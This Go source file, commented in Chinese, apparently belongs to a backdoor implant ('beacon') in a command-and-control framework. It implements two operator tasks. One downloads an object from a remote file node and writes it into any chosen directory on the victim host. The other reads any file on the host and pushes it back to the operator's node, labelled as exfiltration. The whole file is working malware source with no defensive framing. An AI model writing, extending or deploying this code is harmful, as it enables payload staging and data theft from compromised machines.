package main

// 0xA5 文件投递：按内容里的地址与一次性凭据直连文件节点拉取对象，落到目标目录。
//
// 与 0xA8 插件加载共用同一条取件链（WS RAPI[0] + 凭据握手 + fsproto v2 的
// get/chunk/end），因此文件面协议与凭据握手能力（file_cred_v1 / file_proto_v2）
// 对两者是同一套实现。这与 0xA5 的规范口径一致：0xA5 的凭据是**拉取**凭据，
// 后门只负责把对象从文件节点搬到本机磁盘。
//
// 安全要点：
//   - 凭据只在握手帧里当 AES-128 密钥用，不进 URI、不进日志、不进结果；
//   - 落地路径按「目标目录 + 落地名」拼，落地名先做路径段清洗，禁止 .. 与
//     绝对路径把文件写到目录之外；
//   - 落盘用 O_EXCL 之外的模式（覆盖同名文件）是平台行为，这里与之一致，
//     但会在结果里如实回报最终路径与字节数。

import (
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strings"

	"xuantong/tcpproto"
)

// maxDeliverObjectBytes 是 0xA5 单次投递的对象上限。
//
// 与插件取件的 32 MiB 分开：投递是普通文件，允许更大一些；但仍有上限，
// 因为实现是「拉进内存再落盘」，不设上限等于允许一次任务吃光内存。
const maxDeliverObjectBytes = 256 << 20

// executeDeliver 处理 0xA5：从文件节点拉取对象并写入目标目录。
func (b *beacon) executeDeliver(task tcpproto.Task) tcpproto.Result {
	res := tcpproto.Result{TaskID: task.ID, Token: task.Token, Sleep: uint16(b.sleepSeconds())}

	d, err := tcpproto.ParseDeliver(string(task.Content))
	if err != nil {
		return failed(res, err)
	}
	if strings.TrimSpace(d.Credential) == "" {
		return failed(res, errors.New("0xA5 第 2 段（凭据）为空"))
	}
	if strings.TrimSpace(b.cfg.FileNode.PluginRoute) == "" {
		// 路由属于接入配置，不在任务内容里（与 0xA8 同口径）。没有路由就
		// 建不起数据面连接，如实报配置缺失，不静默失败。
		return pluginUnsupported(task, b, "本后门未配置文件拉取路由（beacon.json 的 file_node.plugin_route）")
	}

	filename, err := safeDeliverName(d.Filename)
	if err != nil {
		return failed(res, err)
	}
	targetDir := strings.TrimSpace(d.TargetDir)
	if targetDir == "" {
		return failed(res, errors.New("0xA5 第 4 段（目标目录）为空"))
	}
	dst := filepath.Join(targetDir, filename)

	client, err := dialFS(d.Server, b.cfg.FileNode.PluginRoute, d.Credential)
	if err != nil {
		return pluginError(task, b, "取件握手失败", err)
	}
	defer client.close()

	obj, err := client.pull(maxDeliverObjectBytes)
	if err != nil {
		return pluginError(task, b, "拉取投递对象失败", err)
	}

	// 目标目录不存在时创建（与平台内置后门一致：投递即建目录）。
	if err := os.MkdirAll(filepath.Dir(dst), 0o755); err != nil {
		return failed(res, fmt.Errorf("创建目标目录失败：%w", err))
	}
	if err := os.WriteFile(dst, obj, 0o644); err != nil {
		return failed(res, fmt.Errorf("写入 %s 失败：%w", dst, err))
	}

	sum := sha256.Sum256(obj)
	res.Status = tcpproto.StatusOK
	res.Output = []byte(fmt.Sprintf("投递成功：%s（%d 字节，sha256=%s，%s/%s）",
		dst, len(obj), hex.EncodeToString(sum[:8]), runtime.GOOS, runtime.GOARCH))
	return res
}

// safeDeliverName 清洗落地文件名。
// 只取最后一段（去掉任何目录成分），并拒绝空名、`.`、`..` 与含路径分隔符的
// 形态。这是必须的：落地名来自任务内容，若直接拼接，`../../etc/cron.d/x`
// 这类名字就能把文件写出目标目录。Windows 上还要拒绝盘符与保留名。
func safeDeliverName(name string) (string, error) {
	n := strings.TrimSpace(name)
	if n == "" {
		return "", errors.New("0xA5 第 3 段（落地名）为空")
	}
	// 统一分隔符后只取基名：反斜杠在 Windows 上是分隔符，在 Linux 上不是，
	// 但投递名是跨平台的，两种都当成分隔符处理更安全。
	n = strings.ReplaceAll(n, `\`, "/")
	n = filepath.Base(n)
	if n == "." || n == ".." || n == "/" || n == "" {
		return "", fmt.Errorf("落地名非法：%q", name)
	}
	if strings.ContainsAny(n, `/\:*?"<>|`) {
		return "", fmt.Errorf("落地名含非法字符：%q", name)
	}
	return n, nil
}

// maxExfilObjectBytes 是 0xA6 单次回传的对象上限。
//
// 回传同样走「读进内存再推送」，因此必须有上限；超限时如实报「文件过大」
// 让操作员改用别的手段，而不是读到一半 OOM。
const maxExfilObjectBytes = 256 << 20

// executeExfil 处理 0xA6：把主机上的文件推送到文件节点。
//
// 内容三段：地址|凭据|目标文件路径。凭据是**推送**方向的拉取式凭据
// （master 侧铸发 PUSH 凭据，后门持有它做握手），不进任何回执。
func (b *beacon) executeExfil(task tcpproto.Task) tcpproto.Result {
	res := tcpproto.Result{TaskID: task.ID, Token: task.Token, Sleep: uint16(b.sleepSeconds())}

	x, err := tcpproto.ParseExfil(string(task.Content))
	if err != nil {
		return failed(res, err)
	}
	if strings.TrimSpace(x.Credential) == "" {
		return failed(res, errors.New("0xA6 第 2 段（凭据）为空"))
	}
	if strings.TrimSpace(b.cfg.FileNode.PushRoute) == "" {
		// 推送方向与取件方向在文件节点上是**不同的路由槽**（RAPI[2] vs
		// RAPI[1]）。拿取件路由去发推送帧会被当成畸形请求拒掉，所以缺配置
		// 时如实报缺，不拿 plugin_route 顶替。
		return pluginUnsupported(task, b, "本后门未配置文件回传路由（beacon.json 的 file_node.push_route）")
	}
	path := strings.TrimSpace(x.TargetPath)
	if path == "" {
		return failed(res, errors.New("0xA6 第 3 段（目标文件路径）为空"))
	}

	info, err := os.Stat(path)
	if err != nil {
		return failed(res, fmt.Errorf("读取 %s 失败：%w", path, err))
	}
	if info.IsDir() {
		return failed(res, fmt.Errorf("%s 是目录，不能回传", path))
	}
	if info.Size() > maxExfilObjectBytes {
		return failed(res, fmt.Errorf("%s 超过回传上限 %d 字节", path, maxExfilObjectBytes))
	}
	data, err := os.ReadFile(path)
	if err != nil {
		return failed(res, fmt.Errorf("读取 %s 失败：%w", path, err))
	}

	client, err := dialFSOp(x.Server, b.cfg.FileNode.PushRoute, x.Credential, fsOpPush)
	if err != nil {
		return pluginError(task, b, "回传握手失败", err)
	}
	defer client.close()

	// extra 带上来源主机与原始路径，便于运营侧区分同名文件。
	extra := "xuantong-tcp|exfil|" + path
	objectKey, err := client.push(data, filepath.Base(path), extra)
	if err != nil {
		return pluginError(task, b, "推送文件失败", err)
	}

	sum := sha256.Sum256(data)
	res.Status = tcpproto.StatusOK
	res.Output = []byte(fmt.Sprintf("回传成功：%s（%d 字节，sha256=%s，对象=%s）",
		path, len(data), hex.EncodeToString(sum[:8]), objectKey))
	return res
}
